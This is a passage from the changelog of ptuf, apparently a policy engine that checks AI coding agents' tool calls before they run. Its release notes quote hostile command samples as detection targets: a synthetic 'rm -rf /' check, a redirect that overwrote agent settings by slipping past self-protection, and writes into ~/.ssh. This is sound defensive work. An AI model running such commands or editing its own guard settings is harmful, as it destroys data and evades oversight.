  tagged release once the maintainer creates `watany-dev/homebrew-tap`
  and adds the `HOMEBREW_TAP_TOKEN` Actions secret. See
  `docs/RELEASING.md` "One-time setup" for the runbook.
- `homepage` added to `Cargo.toml` (required by cargo-dist for Homebrew
  formula generation).
- README and `docs/install.md` now document mise (`ubi` backend) and aqua
  (`github_release`) as no-curl install paths consuming the existing
  release archives.

## [0.1.0] - 2026-05-13

### BREAKING
- **CLI surface — zero-base simplification.** `v0.1.0` rewires the
  command grammar around auto-detect and a global `--json` flag.
  Migration guide:
  - `ptuf eval --tool <name> <command>` → `ptuf check --tool <name> <command>`.
    Verb is unified across check / plugin check.
  - `ptuf plugin test <path>` → `ptuf plugin check <path>`. (`test` clashed
    with the plugin DSL's per-rule `tests:` block.)
  - `ptuf doctor [--json]` is **removed**. `ptuf init --dry-run` (with
    optional `--no-verify`) reports the same agent / file state without
    writing or running the synthetic deny check. The
    `tests/contracts/doctor-schema-keys.json` fixture is deleted; the
    `init --json` verify report (`tests/contracts/init-verify-schema-keys.json`)
    is the supported observability surface going forward.
  - `--json` moves from per-subcommand to a **global pre-subcommand flag**:
    `ptuf --json init …` / `ptuf --json check …` / `ptuf --json plugin check …`.
    Subcommand-position `--json` (e.g. `ptuf init --json`) is rejected as
    `UnexpectedArgument`. `ptuf hook <agent>` rejects `--json` at parse
    time because the host's hook envelope is fixed.
  - `ptuf init` runs **auto-detect by default**. Without an agent argument
    it scans `$HOME/.claude/`, `<repo>/.codex/` / `$HOME/.codex/`,
    `<repo>/.github/`, and `<repo>/.kiro/` / `$HOME/.kiro/`, and installs
    every detected agent. Detection of zero agents exits `1` with
    `no agent detected`. `ptuf init <agent>` still pins to a single
    adapter.
  - **Verify is the new default.** `--verify` is removed; install
    automatically runs the synthetic deny + fail-closed checks. `--no-verify`
    opts out, and `--dry-run` (which writes nothing) implicitly disables
    verify.
  - All `init` path-override flags are removed: `--root`, `--hooks`,
    `--config`, `--settings`, `--agent`, `--agent-config`, `--scope`,
    `--profile`. Adapters now derive their write targets from the same
    cwd / `$HOME` lookup the auto-detect uses; `init kiro` falls back to
    `$HOME/.kiro/` when no repo root is found, and `init copilot` requires
    a repo root (returns `RepoRootNotFound`).
  - `InitError::HomeNotSet` and `InitError::RepoRootNotFound` Display
    strings updated to drop references to the removed flags.

### Added
- **GitHub Copilot adapter (`v0.1.0` target).** First-class `copilot`
  agent across hook / init:
  - `ptuf hook copilot` — accepts both snake (`tool_name` / `tool_input`)
    and camel (`toolName` / `toolArgs`) input shapes, applies tool name
    mapping (`bash`→`Bash`, `view`→`Read`, `edit`→`Edit`, `create`→`Write`,
    `web_fetch`→`WebFetch`, `powershell`→`Bash`), and writes a *bare* JSON
    envelope (`{"permissionDecision":"deny","permissionDecisionReason":"…"}`)
    on `Deny`. Because Copilot's hook protocol treats non-zero exit as a
    hook *failure* and may let the call through, every Decision — including
    the reserved `core.engine.invalid-payload` and
    `core.engine.policy-load-failed` rules — exits `0` to stay
    fail-closed. `Ask` is demoted to `Deny`.
  - `ptuf init copilot` — atomically writes
    `<repo>/.github/hooks/ptuf.json` with both `bash` and `powershell`
    command strings on the `preToolUse` array. Idempotent (detects
    existing entries via the `hook copilot` command tail).
  - `audit.agent` now accepts `"copilot"` alongside `claude-code` and
    `codex`.
- `ptuf init <agent>` install verification — after writing the hook
  configuration, runs a builtin-only Engine against a synthetic
  `rm -rf /` payload to confirm `core.filesystem.destructive-rm` fires,
  then forces a plugin-load failure to confirm the
  `core.engine.policy-load-failed` fail-closed path. If either check
  fails the install is rolled back to its pre-write state and the
  command exits `1`. `ptuf --json init` emits a `schemaVersion: 1`
  machine-readable report. `--no-verify` skips the checks; `--dry-run`
  implicitly disables them.
- `try_decide(&HookInput) -> Result<Decision, EngineError>` — fallible
  variant of `decide()` that surfaces config / plugin load errors instead
  of falling back to a default-configured engine. Embedded callers that
  want the same fail-closed contract as the CLI now have a direct API
  (review §1.6).
- `Bash::has_command_substitution: bool` — the shell parser now flags
  whether the command string contained a `` ` … ` `` or `$(…)` opening
  (including `$(…)` inside double-quoted spans). The substitution body
  is still folded into the surrounding word as opaque text; rules that
  need pessimistic handling can opt in by reading this flag (review §3.3).
- `Engine::drain_audit_write_warnings()` — accumulates per-record audit
  write failures (permission denied, disk full, …). The CLI hook and
  check entry points now drain these to stderr after each decision so
  silent audit loss is observable. Open failures continue to surface
  through `Engine::audit_warning()` (review D9).
- `core.engine.dynamic-eval` rule (Ask / Medium / overridable) — flags
  two-stage execution shapes such as `bash -c …`, `sh -c …`,
  `python -c …`, `node -e …`, `perl -e …`, `ruby -c|-e …`, and
  `eval …`. The inner code is opaque to the parser, so other rules
  cannot inspect what will actually run; the new rule asks the user to
  confirm. `sudo` wrappers are unwrapped before matching. Default-enabled
  via the new `core.engine` policy pack (review §2 / D4).
- `Pipeline.redirects: Vec<Redirect>` and `Bash::has_redirect` /
  `has_heredoc` / `has_process_substitution` parser surfaces. The
  tokenizer now recognises `>` / `>>` / `<` / `2>` / `&>` redirect
  operators with their target words, captures heredoc bodies up to the
  terminator (`<<TAG` / `<<-TAG`), and absorbs process substitution
  (`<(…)` / `>(…)`) into a single paren-balanced word. These let rules
  judge per-pipeline shapes that previously fell through the parser
  (review §2 / D4).
- `Engine::builder()` — canonical entry point for embed callers that
  want to inject a `Config`, `PluginSet`, `AuditSink`, or `repo_root`
  without going through `Engine::for_cwd`. Every builder-built engine
  runs `ProtectedPaths::collect_with_env`, so `binary` / claude / codex
  settings are populated even with `Config::default()`. Closes the
  embed-fallback gap left by the removed `Engine::default` shim
  (review §1.7).
- `Engine::protected_paths()` — read-only accessor for the engine's
  resolved self-protection target set. Useful for embed callers and
  tests that want to assert the binary / settings guardrail was wired.
- `PathFact { tool, raw, expanded, absolute, canonical_or_raw, origin }`
  expanded out of the previous `FilePath` shape. `expanded` carries the
  `~` / `$HOME`-resolved form, `absolute` adds the `base_dir` join when
  the input was relative, and `canonical_or_raw` falls back to
  `absolute` for any I/O failure (missing file, permission denied,
  symlink loop). `pub type FilePath = PathFact;` keeps the historical
  name compiling. `PathOrigin` distinguishes `ToolInputDirect`
  (`file_path`, MCP `path`) / `ToolInputNested` (`files[].path`,
  `paths[]`, `items[].path`) / `ApplyPatch` / `BashRedirect` (engine
  emits these from `Pipeline.redirects` so self-protection sees the
  same view as file-tool inputs) (review D8).
- `facts::path::from_bash_redirects(bash, repo_root) -> Vec<PathFact>`
  — public helper that walks a parsed `Bash`'s `Pipeline.redirects` and
  returns one `PathFact { origin: BashRedirect, tool: Write }` per
  non-heredoc target. The engine uses it to feed self-protection;
  embed callers can reuse it without reimplementing the walk.
- `ProtectedPaths::classify_input_with_paths_pair(input, paths, extra)`
  — sibling of `classify_input_with_paths` that classifies the union
  of two `PathFact` slices (tool-input-derived and engine-supplied)
  without forcing the caller to allocate a merged `Vec`.
- Verified release artifacts with `SHA256SUMS`, GitHub artifact attestations,
  and SPDX JSON SBOM publication.
- `x86_64-unknown-linux-musl` release target for portable Linux installs.

### Changed
- `tokenize` in `src/facts/shell.rs` now asserts forward progress on
  every `read_word` call (`debug_assert!(advanced > 0)`), and
  `read_word` documents the contract that callers strip whitespace and
  separator bytes before invocation (review §3.5).
- `core.secrets.sensitive-path-to-network` is now judged per pipeline
  (segment) instead of command-wide. Unrelated segments such as
  `ls ~/.ssh; curl https://example.com` no longer fire the rule, while
  pipelines that redirect into a sensitive path
  (`curl https://x > ~/.ssh/foo`) still deny via the new
  `Pipeline.redirects` surface. When `Bash::has_command_substitution`
  is set the rule falls back to the previous command-wide co-occurrence
  to preserve the safety-first false-positive bias (review D5).
- `crate::decide` (and the engine's per-decide path) now classifies
  Bash redirect operands (`> file`, `>> file`, `< file`, `2> file`,
  `&> file`) against `ProtectedPaths`. Previously only positional
  arguments to known writer heads (`rm`, `cp`, `mv`, …) were inspected,
  so `echo y > ~/.claude/settings.json` slipped past
  `core.self_protection.claude-settings`. Scripts that intentionally
  redirect into a self-protection target may now produce new Deny
  decisions; this is a bug-fix-class behaviour change (review D8).
- `crate::decide`'s embed fallback (when `Engine::for_cwd` cannot
  discover a config) now goes through `Engine::builder().agent(
  "embed-fallback").build()`. The fallback engine therefore populates
  `ProtectedPaths` with the running binary and HOME-rooted claude /
  codex settings, where the previous `Engine::default()` fallback left
  those slots empty. Embedded callers that depended on the empty
  fallback to bypass self-protection will see new Deny decisions for
  binary / settings edits (review §1.7).
- `ProtectedPaths::collect_with_env` now pre-canonicalises every
  target path (binary, configs, plugins, claude / codex settings, hook
  scripts) at collect time. `path_matches` only canonicalises the
  candidate side at match time. Net effect is a single `canonicalize()`
  per target instead of per match; behaviour is unchanged for files
  whose canonical form is stable across decides (review D8).
- Unix release archives are published as `.tar.gz` and Windows archives as
  `.zip`.
- Installation docs now prefer pinned archive downloads with checksum and
  attestation verification over installer scripts.

### BREAKING
- `Bash` (in `ptuf::facts::shell`) gained a public field
  `has_command_substitution`. Pattern-matching `Bash { segments }`
  exhaustively now requires `..`. The struct is constructed only by
  `parse()` so this matters for downstream consumers that destructure it.
- `Bash` further gained `has_redirect`, `has_heredoc`, and
  `has_process_substitution` public fields, and `Pipeline` gained
  `redirects: Vec<Redirect>` (with companion `Redirect` / `RedirectOp`
  types). Exhaustive destructuring of `Bash` / `Pipeline` requires `..`.
  Both types are constructed only by `parse()`.
- `impl Default for Engine` was removed. Callers that relied on
  `Engine::default()` should switch to `Engine::builder().build()` (or
  `Engine::for_cwd()` when project policy is desired). The builder
  populates `ProtectedPaths` whereas the deleted `Default` shim left
  it empty, so the new construction path is *not* a drop-in
  replacement when the caller expected self-protection to be a noop
  (review §1.7).
- `FilePath` is now a type alias for `PathFact`. Existing field
  accesses (`fp.tool` / `fp.raw` / `fp.absolute`) keep compiling, but
  exhaustive struct destructuring (`FilePath { tool, raw, absolute }`)
  now requires `..` because the underlying `PathFact` adds `expanded`,
  `canonical_or_raw`, and `origin` (review D8).

### Security
- `ptuf update` now passes `--locked` to `cargo install` so the
  transitive dependency graph is pinned to the published `Cargo.lock`
  rather than re-resolved at install time.
- `ptuf update --version <older-tag>` is rejected unless `--force` is
  also given, preventing accidental rollbacks to known-vulnerable
  releases. Pre-release tags emit an advisory line and skip the guard
  because they cannot be safely ordered against bare semver.
- `ptuf init` now writes host configuration files
  (`~/.claude/settings.json`, `<repo>/.codex/hooks.json`,
  `<repo>/.codex/config.toml`, `<repo>/.github/hooks/ptuf.json`,
  `<repo>/.kiro/agent.json`) with mode `0600` on Unix instead of relying
  on the process umask. Prevents world-readable hook configurations on
  shared hosts. Behaviour on Windows is unchanged (NTFS ACLs are
  inherited from the parent directory).
- `ptuf update` now downloads the prebuilt installer to a tmp file and
  runs `gh attestation verify <file> --repo watany-dev/ptuf` before
  executing it, replacing the previous `curl … | sh` pipeline that
  trusted the network response. Pass `--skip-attestation` (or set
  `PTUF_UPDATE_SKIP_ATTESTATION=1`) to bypass the check on hosts without
  GitHub CLI; the bypass emits a `WARNING` line to stderr so the
  unverified install is auditable. When `gh` is missing without the
  bypass flag, ptuf exits `1` and leaves the downloaded script on disk
  for manual inspection. Cargo-managed installs are unaffected.

## [0.0.1] - 2026-05-05

Initial public release.

### Added
- `ptuf hook <agent>` adapter for Claude Code and Codex `PreToolUse` hooks
- `ptuf eval` one-shot evaluator for shell use and debugging
- `ptuf init claude-code` / `ptuf init codex` idempotent installers
- `ptuf doctor [--json]` diagnostics for binary, config, plugins, and hook wiring
- `ptuf plugin test <path>` for rule-local `tests.deny` / `tests.allow`
- Built-in policy packs: filesystem, network, secrets, git, self-protection, and
  opt-in project hygiene
- Tool-aware fact extraction for `Bash`, `Read`, `Edit`, `Write`, `WebFetch`,
  and generic `mcp__<server>__<tool>` payloads
- Layered YAML config (`/etc/ptuf/policy.yaml`, `~/.config/ptuf/config.yaml`,
  `<repo>/.ptuf.yaml`, `<repo>/.ptuf.local.yaml`) with YAML plugins
- Audit JSONL with `schemaVersion: 1`, `agent`, `pluginVersions`, and
  `allowlistId`
- Pre-built binaries for `x86_64-unknown-linux-gnu`,
  `aarch64-unknown-linux-gnu`, `x86_64-apple-darwin`, `aarch64-apple-darwin`,
  and `x86_64-pc-windows-msvc`
- `curl | sh` and PowerShell installers via cargo-dist
- crates.io publication

[Unreleased]: https://github.com/watany-dev/ptuf/compare/v0.7.4...HEAD
[0.7.4]: https://github.com/watany-dev/ptuf/compare/v0.7.3...v0.7.4
[0.7.3]: https://github.com/watany-dev/ptuf/compare/v0.7.2...v0.7.3
[0.7.2]: https://github.com/watany-dev/ptuf/compare/v0.7.1...v0.7.2
[0.7.1]: https://github.com/watany-dev/ptuf/compare/v0.7.0...v0.7.1
[0.7.0]: https://github.com/watany-dev/ptuf/compare/v0.6.0...v0.7.0
[0.6.0]: https://github.com/watany-dev/ptuf/compare/v0.5.0...v0.6.0
[0.5.0]: https://github.com/watany-dev/ptuf/compare/v0.4.1...v0.5.0
[0.4.1]: https://github.com/watany-dev/ptuf/compare/v0.4.0...v0.4.1
[0.4.0]: https://github.com/watany-dev/ptuf/compare/v0.3.0...v0.4.0
[0.3.0]: https://github.com/watany-dev/ptuf/compare/v0.2.0...v0.3.0
[0.2.0]: https://github.com/watany-dev/ptuf/compare/v0.1.1...v0.2.0
[0.1.1]: https://github.com/watany-dev/ptuf/compare/v0.1.0...v0.1.1
[0.1.0]: https://github.com/watany-dev/ptuf/releases/tag/v0.1.0
[0.0.1]: https://github.com/watany-dev/ptuf/releases/tag/v0.0.1
